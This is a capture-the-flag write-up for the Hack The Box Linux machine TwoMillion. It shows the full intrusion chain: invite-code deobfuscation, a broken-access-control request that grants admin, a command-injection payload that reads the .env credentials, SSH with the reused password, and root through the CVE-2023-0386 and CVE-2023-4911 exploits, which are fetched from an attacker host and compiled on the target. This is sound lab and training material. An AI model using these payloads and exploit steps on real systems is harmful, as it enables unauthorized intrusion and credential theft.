# TwoMillion — Hack The Box

**OS:** Linux (Ubuntu 22.04)  
**Difficulty:** Easy  
**IP:** 10.129.229.66  

---

## Summary

TwoMillion is an Easy Linux machine themed around the original HackTheBox invite code challenge. The attack chain involves reverse-engineering a JavaScript obfuscation scheme (ROT13 + Base64) to generate an invite code, then exploiting a Broken Access Control (BAC) vulnerability in the REST API to escalate to admin. From there, a command injection in the VPN generation endpoint leaks database credentials from a `.env` file, granting SSH access. Privilege escalation leverages CVE-2023-0386, an OverlayFS kernel exploit in Linux kernel 5.15.70, to achieve root. An alternative path via CVE-2023-4911 (Looney Tunables — glibc buffer overflow) also works.

---

## Attack Chain

```
Nmap → Port 80 (nginx) + Port 22 (SSH)
  → Reverse-engineer invite code (ROT13 + Base64)
    → Register account → Login → Get PHPSESSID
      → API enumeration → /api/v1 reveals all endpoints
        → PUT /admin/settings/update → set is_admin=1 (BAC)
          → POST /admin/vpn/generate → Command Injection
            → cat .env → DB_PASSWORD=SuperDuperPass123
              → SSH as admin → user.txt
                → CVE-2023-0386 OverlayFS → root.txt
```

---

## Enumeration

### Port Scan

```bash
nmap -sV -Pn 10.129.229.66
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH |
| 80 | HTTP | nginx |

### DNS Setup

The site redirects to `2million.htb`, so we add it to `/etc/hosts`:

```bash
echo "10.129.229.66 2million.htb" | sudo tee -a /etc/hosts
```

---

## Exploitation — Invite Code Generation

### Step 1: Reverse-Engineering the Invite System

Visiting `http://2million.htb/invite` shows an invite code input form. Inspecting the page source reveals obfuscated JavaScript referencing an API endpoint. Calling it:

```bash
curl -X POST http://2million.htb/api/v1/invite/how/to/generate
```

The response contains a ROT13-encoded message. Decoding it reveals:

> "In order to generate the invite code, make a POST request to /api/v1/invite/generate"

### Step 2: Generate and Decode the Invite Code

```bash
curl -X POST http://2million.htb/api/v1/invite/generate
```

The response returns a Base64-encoded invite code. Decode it:

```bash
echo "XXXX=" | base64 -d
```

### Step 3: Register and Login

Navigate to `http://2million.htb/invite`, enter the decoded invite code, then register a new account. After logging in, grab the session cookie from the browser console:

```javascript
document.cookie
```

---

## API Enumeration

Using the session cookie, enumerate all API endpoints:

```bash
curl -s http://2million.htb/api/v1 \
  -b "PHPSESSID=XXXX" | json_pp
```

Key endpoints discovered:

| Method | Endpoint | Purpose |
|--------|----------|---------|
| GET | `/api/v1/admin/auth` | Check if current user is admin |
| PUT | `/api/v1/admin/settings/update` | Update user settings (including admin status) |
| POST | `/api/v1/admin/vpn/generate` | Generate a VPN config file |

---

## Broken Access Control — Escalate to Admin

The `/api/v1/admin/settings/update` endpoint accepts a PUT request that can set `is_admin` to 1. There is no server-side authorization check to verify the requester is actually an admin:

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update \
  -b "PHPSESSID=XXXX" \
  -H "Content-Type: application/json" \
  -d '{"email":"user@email.com","is_admin":1}'
```

Verify the escalation:

```bash
curl -s http://2million.htb/api/v1/admin/auth \
  -b "PHPSESSID=XXXX"
```

Returns `{"message":true}` — we are now admin.

---

## Command Injection — Leak .env Credentials

The admin VPN generation endpoint passes the `username` parameter unsanitized into a shell command. By injecting a semicolon and a command, we can execute arbitrary OS commands:

```bash
SESS="PHPSESSID_VALUE"

# First ensure admin status
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update \
  -b "PHPSESSID=$SESS" \
  -H "Content-Type: application/json" \
  -d '{"email":"abc@gmail.com","is_admin":1}'

# Command injection to read .env
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -b "PHPSESSID=$SESS" \
  -H "Content-Type: application/json" \
  -d '{"username":"test;cat /var/www/html/.env;"}'
```

**Leaked credentials from `.env`:**
```
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

---

## SSH Access — User Flag

The database password is reused for the system `admin` account:

```bash
ssh admin@10.129.229.66
# Password: SuperDuperPass123

cat ~/user.txt
```

---

## Privilege Escalation — CVE-2023-0386 (OverlayFS)

### Discovery

After landing SSH, check the kernel version:

```bash
uname -r
# 5.15.70-051570-generic
```

Kernel 5.15.70 is vulnerable to CVE-2023-0386, an OverlayFS fuse exploit that allows unprivileged users to set SUID/capabilities on files in an overlay mount.

Also check `/var/mail/admin` — it contains a hint about kernel vulnerabilities:

```bash
cat /var/mail/admin
```

### Exploitation

**On Kali (attacker):**
```bash
git clone https://github.com/Markakd/CVE-2023-0386
cd CVE-2023-0386
python3 -m http.server 8080
```

**On the target machine:**
```bash
cd /tmp
wget http://KALI:8080/fuse.c
wget http://KALI:8080/exp.c
wget http://KALI:8080/getshell.c
wget http://KALI:8080/Makefile
make

mkdir -p ovlcap/lower
./fuse ./ovlcap/lower ./gc &
sleep 2
./exp

whoami
# root

cat /root/root.txt
```

**How CVE-2023-0386 works:** The exploit creates a FUSE filesystem that serves a file with SUID capabilities. When this filesystem is used as a lower layer in an OverlayFS mount, the kernel incorrectly preserves the capabilities during a copy-up operation. The resulting file in the upper layer retains SUID/capabilities, allowing privilege escalation to root.

---

## Alternative PrivEsc — CVE-2023-4911 (Looney Tunables)

The system also runs glibc 2.35, which is vulnerable to CVE-2023-4911:

| Detail | Value |
|--------|-------|
| CVE | CVE-2023-4911 |
| Name | Looney Tunables |
| Component | glibc dynamic loader (`ld.so`) |
| Vector | `GLIBC_TUNABLES` environment variable |
| Impact | Buffer overflow → arbitrary code execution as root |

```bash
git clone https://github.com/leesh3288/CVE-2023-4911
cd CVE-2023-4911
python3 gen_payload.py
gcc exp.c -o exp2
./exp2
# → root!
```

---

## Flags

| Flag | Location |
|------|----------|
| user.txt | `/home/admin/user.txt` |
| root.txt | `/root/root.txt` |

---

## CVEs Used

| CVE | Component | Description |
|-----|-----------|-------------|
| CVE-2023-0386 | Linux Kernel OverlayFS | FUSE-based capability bypass allows unprivileged SUID file creation |
| CVE-2023-4911 | glibc 2.35 (`ld.so`) | Buffer overflow in GLIBC_TUNABLES handling (Looney Tunables) |

---

## Key Takeaways

- **JavaScript Deobfuscation** — Invite code required decoding ROT13 and Base64. Always inspect client-side JavaScript for hidden API endpoints
- **API Enumeration** — Calling the base API endpoint (`/api/v1`) listed all routes, including admin-only ones. Always check if an API has a self-documenting root endpoint
- **Broken Access Control (OWASP #1)** — The admin settings endpoint accepted `is_admin=1` from any authenticated user. No authorization check on the server side
- **Command Injection** — The `username` field in the VPN generation endpoint was concatenated directly into a shell command without sanitization. Semicolons allowed chaining arbitrary commands
- **`.env` File Leaks** — Application `.env` files often contain database credentials that are reused for system accounts. Always check for `.env` files after gaining code execution
- **Check `/var/mail/`** — System mail may contain hints about recent patches, vulnerabilities, or administrative communications
- **Kernel Version Matters** — Always run `uname -r` and cross-reference with known kernel CVEs. Ubuntu 22.04 with kernel 5.15.70 has multiple escalation paths
